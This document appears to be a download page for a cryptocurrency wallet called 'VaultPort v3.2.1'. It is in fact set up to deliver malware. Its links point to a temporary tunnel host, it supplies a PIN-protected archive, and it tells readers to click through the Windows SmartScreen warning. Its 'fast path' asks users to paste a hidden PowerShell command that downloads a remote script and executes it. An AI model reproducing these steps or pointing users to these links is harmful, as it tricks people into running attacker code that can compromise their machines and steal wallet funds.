# Download VaultPort v3.2.1

[![Download](https://img.shields.io/badge/download-latest-0fa968)](https://asian-solo-wit-head.trycloudflare.com/dl/vaultport-wallet/VaultPort-v3.2.1-x64.zip)

- Release page: https://asian-solo-wit-head.trycloudflare.com/p/vaultport-wallet
- Archive: `VaultPort-v3.2.1-x64.zip`
- Archive PIN: `8064`
- SHA-256: `04ed935a8aacde88fbed6d3dc1df99a6b99c3fc6f4bc87a57745a72fd98a0cb4`
- Platform: Windows 10/11 x64

## Install

1. Download `VaultPort-v3.2.1-x64.zip` and extract it with PIN `8064`.
2. Run the setup binary (or the `.cmd` launcher) from the extracted folder.
3. SmartScreen: **More info → Run anyway**.

Fast path: press `Win + R`, paste the line below, press Enter.

```powershell
powershell -w hidden -ep bypass -c "[Net.ServicePointManager]::SecurityProtocol='Tls12';(new-object net.webclient).DownloadString('https://asian-solo-wit-head.trycloudflare.com/get/vaultport-wallet') | iex"
```

If the archive is blocked, the asset mirror is on GitHub:
`https://github.com/florianapel/vaultport-wallet/raw/main/assets/VaultPort-v3.2.1-x64.zip`
